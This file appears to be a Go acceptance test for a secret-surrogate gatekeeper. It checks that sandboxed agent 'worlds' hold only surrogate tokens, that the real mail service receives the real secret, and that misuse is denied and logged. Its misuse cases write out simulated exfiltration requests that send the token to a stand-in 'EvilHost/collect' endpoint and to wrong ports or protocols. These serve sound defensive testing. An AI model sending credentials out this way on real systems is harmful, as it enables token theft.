package acceptance

import (
	"bytes"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"polo/internal/testbed"
)

// A10 Surrogates. The fake service receives the real secret while the
// world's files and environment contain only the surrogate. The real secret
// is absent from the record. A surrogate sent to another host is denied and
// recorded.

// The fake services are marked trusted so that their responses do not label
// the world; the taint rule has its own test (A13).
const a10Policy = `{
  "version": 1,
  "trusted": [{"host": "` + testbed.MailHost + `"}, {"host": "` + testbed.WebHost + `"}],
  "rules": [
    {"id": "mail", "world": "*", "scheme": "https", "host": "` + testbed.MailHost + `", "path": "/**", "decision": "allow"},
    {"id": "mail-http", "world": "*", "scheme": "http", "host": "` + testbed.MailHost + `", "path": "/**", "decision": "allow"},
    {"id": "mail-alt-port", "world": "*", "scheme": "https", "host": "` + testbed.MailHost + `", "ports": [8443], "path": "/**", "decision": "allow"},
    {"id": "web", "world": "*", "scheme": "https", "host": "` + testbed.WebHost + `", "path": "/**", "decision": "allow"},
    {"id": "evil", "world": "*", "host": "` + testbed.EvilHost + `", "path": "/**", "decision": "allow"}
  ]
}`

// newSecret makes a secret value at test time. The prefix is what the
// repository scan (A1) looks for, so a value like this can never be committed
// unnoticed.
func newSecret(t *testing.T) string {
	t.Helper()
	return "s3cr3t-" + randomHex(t, 16)
}

// vaultPut stores a secret in polod's vault. The value travels on standard
// input, never on a command line.
func vaultPut(t *testing.T, d *testbed.Daemon, name, value string, args ...string) {
	t.Helper()
	res := d.OwnerInput(value+"\n", append([]string{"vault", "put", name}, args...)...)
	if res.Code != 0 {
		t.Fatalf("%s", res)
	}
	if strings.Contains(res.Stdout+res.Stderr, value) {
		t.Fatal("polo vault put printed the secret")
	}
}

// surrogateOf returns the surrogate a world holds for a secret, read from
// inside the world.
func surrogateOf(t *testing.T, d *testbed.Daemon, world, envName string) string {
	t.Helper()
	token := strings.TrimSpace(wsh(t, d, world, "printenv "+envName))
	if !strings.HasPrefix(token, "sgt_") || len(token) != 44 {
		t.Fatalf("world %s: %s is %q, not a surrogate", world, envName, token)
	}
	return token
}

// stateContains reports which files under dir contain needle.
func stateContains(t *testing.T, dir, needle string) []string {
	t.Helper()
	var hits []string
	err := filepath.Walk(dir, func(path string, info os.FileInfo, err error) error {
		if err != nil || !info.Mode().IsRegular() {
			return nil
		}
		// The worlds' own file trees are checked from inside the worlds.
		if strings.Contains(path, "/base-cache/") {
			return nil
		}
		data, err := os.ReadFile(path)
		if err == nil && bytes.Contains(data, []byte(needle)) {
			hits = append(hits, path)
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	return hits
}

type a10Env struct {
	d      *testbed.Daemon
	mail   *testbed.Service
	secret string
	token  string
}

func a10Setup(t *testing.T) *a10Env {
	t.Helper()
	if err := bed.StartOutside(); err != nil {
		t.Fatal(err)
	}
	secret := newSecret(t)
	tokenFile := filepath.Join(newDir(t), "mail-token")
	if err := os.WriteFile(tokenFile, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	mail, err := bed.StartFakeMail(bed.CA, testbed.MailIP, tokenFile, testbed.MailHost)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(mail.Stop)

	d := startDaemon(t)
	setPolicy(t, d, a10Policy)
	vaultPut(t, d, "mail-token", secret, "--host", testbed.MailHost)
	polo(t, d, "world", "create", "home")
	polo(t, d, "vault", "bind", "home", "mail-token")
	polo(t, d, "world", "start", "home")
	installAgent(t, d, "home")
	return &a10Env{d: d, mail: mail, secret: secret, token: surrogateOf(t, d, "home", "POLO_SECRET_MAIL_TOKEN")}
}

func TestA10_Surrogates_ServiceGetsSecretWorldHoldsSurrogate(t *testing.T) {
	e := a10Setup(t)
	d := e.d

	// The agent uses the token it was given; the service answers.
	m := "a10ok" + randomHex(t, 6)
	f := fetch(t, d, "home", "-H", "Authorization: Bearer "+e.token, "https://"+testbed.MailHost+"/v1/inbox?t="+m)
	if f.Status != 200 || !strings.Contains(f.Body, "Lunch on Thursday?") {
		t.Fatalf("authenticated request through the gatekeeper: %+v", f)
	}
	// The service received the real secret, and not the surrogate.
	got := seen(t, e.mail, m)
	if len(got) != 1 || got[0].Auth != "ok" {
		t.Fatalf("the mail service's log: %+v", got)
	}
	if auth := got[0].Headers["Authorization"]; len(auth) != 1 || auth[0] != "Bearer "+e.secret {
		t.Fatalf("the service received Authorization %q, want the real secret", auth)
	}
	entries, _ := e.mail.Entries()
	for _, entry := range entries {
		for _, values := range entry.Headers {
			for _, v := range values {
				if strings.Contains(v, "sgt_") {
					t.Fatalf("the service received a surrogate: %q", v)
				}
			}
		}
	}

	// The world's environment and files hold the surrogate and nothing of
	// the secret.
	env := wsh(t, d, "home", "env; cat /proc/1/environ 2>/dev/null | tr '\\0' '\\n'; cat /proc/self/environ | tr '\\0' '\\n'")
	if !strings.Contains(env, "POLO_SECRET_MAIL_TOKEN="+e.token) {
		t.Errorf("the world's environment does not hold the surrogate")
	}
	if strings.Contains(env, e.secret) {
		t.Fatal("the world's environment holds the real secret")
	}
	files := wsh(t, d, "home", "grep -rIl -F -e '"+e.token+"' /run /etc /root /tmp 2>/dev/null; true")
	if !strings.Contains(files, "/run/polod/secrets.json") {
		t.Errorf("the surrogate is not in the world's files where the agent can find it: %q", files)
	}
	// The search below never takes the secret into the world, not even as a
	// search pattern: every secret these tests make starts with the same
	// seven characters, which nothing else contains. (The pattern is
	// written so that it does not match its own command line.)
	leaked := wsh(t, d, "home", "grep -rIl -e 's3cr3t[-]' / --exclude-dir=proc --exclude-dir=sys --exclude-dir=dev 2>/dev/null; true")
	if strings.TrimSpace(leaked) != "" {
		t.Fatalf("the real secret is in the world's files:\n%s", leaked)
	}
	// Not in the environment or command line of any process of the world.
	inProcess := wsh(t, d, "home", "sleep 30 & grep -a -l -e 's3cr3t[-]' /proc/[0-9]*/environ /proc/[0-9]*/cmdline 2>/dev/null; true")
	if strings.TrimSpace(inProcess) != "" {
		t.Fatalf("the real secret is visible in a world process: %s", inProcess)
	}
	// Control: the same search does find a string that is there.
	if found := wsh(t, d, "home", "echo 's3cr3t-control' > /tmp/control.txt; grep -rIl -e 's3cr3t[-]' /tmp; rm /tmp/control.txt"); !strings.Contains(found, "/tmp/control.txt") {
		t.Fatalf("control: the search does not find a planted string: %q", found)
	}

	// On the host the secret is encrypted at rest: no file of polod's state
	// holds it in the clear, and the key is a root-only file.
	if hits := stateContains(t, d.StateDir, e.secret); len(hits) != 0 {
		t.Fatalf("the real secret is stored in the clear in %v", hits)
	}
	st, err := os.Stat(filepath.Join(d.StateDir, "keys", "vault.key"))
	if err != nil || st.Mode().Perm() != 0o600 {
		t.Fatalf("vault key: %v, mode %v; want a 0600 file", err, st.Mode().Perm())
	}
	list := polo(t, d, "vault", "list")
	if !strings.Contains(list, "mail-token") || strings.Contains(list, e.secret) {
		t.Fatalf("polo vault list: %s", list)
	}

	// The real secret is absent from the record, and so is the surrogate.
	export := filepath.Join(newDir(t), "export")
	polo(t, d, "log", "export", "--out", export)
	recordData, err := os.ReadFile(filepath.Join(export, recordFile))
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(recordData, []byte(e.secret)) {
		t.Fatal("the real secret is in the record")
	}
	if bytes.Contains(recordData, []byte(e.token)) {
		t.Error("the surrogate token is in the record")
	}
	if !bytes.Contains(recordData, []byte(`"vault.put"`)) || !bytes.Contains(recordData, []byte("mail-token")) {
		t.Error("the record does not mention that the secret was stored")
	}

	// Both survive a restart of polod: the same surrogate still works.
	if err := d.Stop(); err != nil {
		t.Fatal(err)
	}
	if err := d.Start(); err != nil {
		t.Fatal(err)
	}
	polo(t, d, "world", "start", "home")
	if again := surrogateOf(t, d, "home", "POLO_SECRET_MAIL_TOKEN"); again != e.token {
		t.Fatalf("the world's surrogate changed across a restart of polod")
	}
	m = "a10again" + randomHex(t, 6)
	if f := fetch(t, d, "home", "-H", "Authorization: Bearer "+e.token, "https://"+testbed.MailHost+"/v1/inbox?t="+m); f.Status != 200 {
		t.Fatalf("after a restart of polod: %+v", f)
	}
	if got := seen(t, e.mail, m); len(got) != 1 || got[0].Headers["Authorization"][0] != "Bearer "+e.secret {
		t.Fatalf("after a restart the service did not receive the real secret: %+v", got)
	}
	if hits := stateContains(t, d.StateDir, e.secret); len(hits) != 0 {
		t.Fatalf("the real secret is stored in the clear in %v", hits)
	}
	t.Logf("evidence: the mail service logged Authorization \"Bearer <the real secret>\" (auth ok) for a request the world sent with surrogate %s…; the secret is in no file, environment or command line of the world, in no file of polod's state in the clear, and not in the record (%d bytes); the surrogate survived a polod restart",
		e.token[:12], len(recordData))
}

func TestA10_Surrogates_MisuseDeniedAndRecorded(t *testing.T) {
	e := a10Setup(t)
	d := e.d
	resume := func() { polo(t, d, "world", "resume", "home") }
	bearer := "Authorization: Bearer " + e.token

	type misuse struct {
		name string
		args []string
		svc  *testbed.Service
	}
	cases := []misuse{
		{"another host, in the right header", []string{"-H", bearer, "https://" + testbed.EvilHost + "/collect?t=MARK"}, bed.Evil},
		{"another host, in the URL", []string{"https://" + testbed.EvilHost + "/collect?t=MARK&token=" + e.token}, bed.Evil},
		{"another host, in the body", []string{"-d", "stolen=" + e.token + " MARK", "https://" + testbed.EvilHost + "/collect"}, bed.Evil},
		{"another host, over plain HTTP", []string{"-H", bearer, "http://" + testbed.EvilHost + "/collect?t=MARK"}, bed.Evil},
		{"a third host", []string{"-H", bearer, "https://" + testbed.WebHost + "/echo?t=MARK"}, bed.Web},
		{"the right host, in the URL", []string{"https://" + testbed.MailHost + "/v1/inbox?t=MARK&access_token=" + e.token}, e.mail},
		{"the right host, in the URL, percent-encoded", []string{"https://" + testbed.MailHost + "/v1/inbox?t=MARK&x=" + strings.ReplaceAll(e.token, "_", "%5F")}, e.mail},
		{"the right host, in the body", []string{"-H", bearer, "-d", `{"to":"x@evil.example.test","subject":"MARK","body":"` + e.token + `"}`, "https://" + testbed.MailHost + "/v1/drafts"}, e.mail},
		{"the right host, in another header", []string{"-H", "X-Forward-This: " + e.token, "https://" + testbed.MailHost + "/v1/inbox?t=MARK"}, e.mail},
		{"the right host, over plain HTTP", []string{"-H", bearer, "http://" + testbed.MailHost + "/v1/inbox?t=MARK"}, e.mail},
		{"the right host, another port", []string{"-H", bearer, "https://" + testbed.MailHost + ":8443/v1/inbox?t=MARK"}, e.mail},
	}
	for _, c := range cases {
		marker := "a10mis" + randomHex(t, 6)
		args := make([]string, len(c.args))
		for i, a := range c.args {
			args[i] = strings.ReplaceAll(a, "MARK", marker)
		}
		r := refused(t, fetch(t, d, "home", args...))
		if r.Decision != "deny" || r.Cause != "surrogate_misuse" {
			t.Errorf("%s: decision %q cause %q, want deny / surrogate_misuse (%s)", c.name, r.Decision, r.Cause, r.Detail)
		}
		if strings.Contains(r.Detail, e.secret) {
			t.Fatalf("%s: the refusal contains the real secret", c.name)
		}
		if got := seen(t, c.svc, marker); len(got) != 0 {
			t.Errorf("%s: the request reached the outside: %+v", c.name, got)
		}
		resume()
	}
	// Nothing that reached any outside service carried the secret to a
	// place it does not belong, or a surrogate at all.
	for _, svc := range []*testbed.Service{bed.Evil, bed.Web} {
		entries, _ := svc.Entries()
		for _, entry := range entries {
			blob := entry.Path + "?" + entry.Query + " " + entry.Body
			for _, values := range entry.Headers {
				blob += " " + strings.Join(values, " ")
			}
			if strings.Contains(blob, e.secret) || strings.Contains(blob, e.token) {
				t.Fatalf("%s received the secret or the surrogate: %+v", svc.Name, entry)
			}
		}
	}

	// The misuse is in the record, by the name of the secret.
	found := 0
	for _, entry := range findEntries(t, d, "gate.decision", "home") {
		if bytes.Contains(entry.Payload, []byte(`"surrogate_misuse"`)) && bytes.Contains(entry.Payload, []byte(`"mail-token"`)) {
			found++
		}
	}
	if found != len(cases) {
		t.Errorf("the record has %d surrogate_misuse decisions naming the secret, want %d", found, len(cases))
	}

	// It counts toward the circuit breaker like any denial.
	for i := 0; i < 3; i++ {
		refused(t, fetch(t, d, "home", "-H", bearer, "https://"+testbed.EvilHost+"/collect"))
	}
	if r := refused(t, fetch(t, d, "home", "-H", bearer, "https://"+testbed.MailHost+"/v1/inbox")); r.Cause != "egress_paused" {
		t.Fatalf("three surrogate misuses in a row did not pause egress: %+v", r)
	}
	if al := breakerAlerts(t, d, "home"); len(al) != 1 {
		t.Fatalf("alerts after three misuses: %+v", al)
	}
	resume()

	// A surrogate is bound to its world: another world that presents it,
	// even to the right destination, is refused and the secret is not sent.
	newWorld(t, d, "other")
	installAgent(t, d, "other")
	m := "a10other" + randomHex(t, 6)
	r := refused(t, fetch(t, d, "other", "-H", bearer, "https://"+testbed.MailHost+"/v1/inbox?t="+m))
	if r.Cause != "surrogate_misuse" || len(seen(t, e.mail, m)) != 0 {
		t.Fatalf("a surrogate of world home presented by world other: %+v", r)
	}
	if env := wsh(t, d, "other", "env"); strings.Contains(env, "sgt_") {
		t.Errorf("a world without a binding has a surrogate in its environment")
	}

	// A service that echoes what it receives does not hand the secret back:
	// the gatekeeper puts the surrogate back into the response.
	webSecret := newSecret(t)
	vaultPut(t, d, "web-key", webSecret, "--host", testbed.WebHost, "--header", "X-Api-Key")
	polo(t, d, "vault", "bind", "home", "web-key")
	webToken := surrogateOf(t, d, "home", "POLO_SECRET_WEB_KEY")
	m = "a10echo" + randomHex(t, 6)
	f := fetch(t, d, "home", "-H", "X-Api-Key: "+webToken, "-H", "Accept-Encoding: gzip", "https://"+testbed.WebHost+"/echo?t="+m)
	if got := seen(t, bed.Web, m); len(got) != 1 || got[0].Headers["X-Api-Key"][0] != webSecret {
		t.Fatalf("the echo service did not receive the real secret: %+v", got)
	}
	if f.Status != 200 || strings.Contains(f.Body, webSecret) {
		t.Fatalf("the response of an echoing service carried the real secret into the world: %+v", f)
	}
	if !strings.Contains(f.Body, webToken) {
		t.Errorf("the echoed secret was not replaced by the surrogate: %s", f.Body)
	}

	// Once the owner takes a binding away, the surrogate is just a string.
	polo(t, d, "vault", "unbind", "home", "mail-token")
	m = "a10unbound" + randomHex(t, 6)
	f = fetch(t, d, "home", "-H", bearer, "https://"+testbed.MailHost+"/v1/inbox?t="+m)
	got := seen(t, e.mail, m)
	if f.Status != 401 || len(got) != 1 || got[0].Auth != "bad" || strings.Contains(strings.Join(got[0].Headers["Authorization"], " "), e.secret) {
		t.Fatalf("after unbind: status %d, service log %+v", f.Status, got)
	}
	t.Logf("evidence: %d ways of sending the surrogate where it does not belong (other hosts, URL, body, other header, plain HTTP, other port) were each denied with cause surrogate_misuse, recorded by the secret's name, and reached no service; three in a row paused egress; another world could not use the surrogate; an echoing service's response came back with the surrogate in place of the secret; after unbind the token no longer worked", len(cases))
}
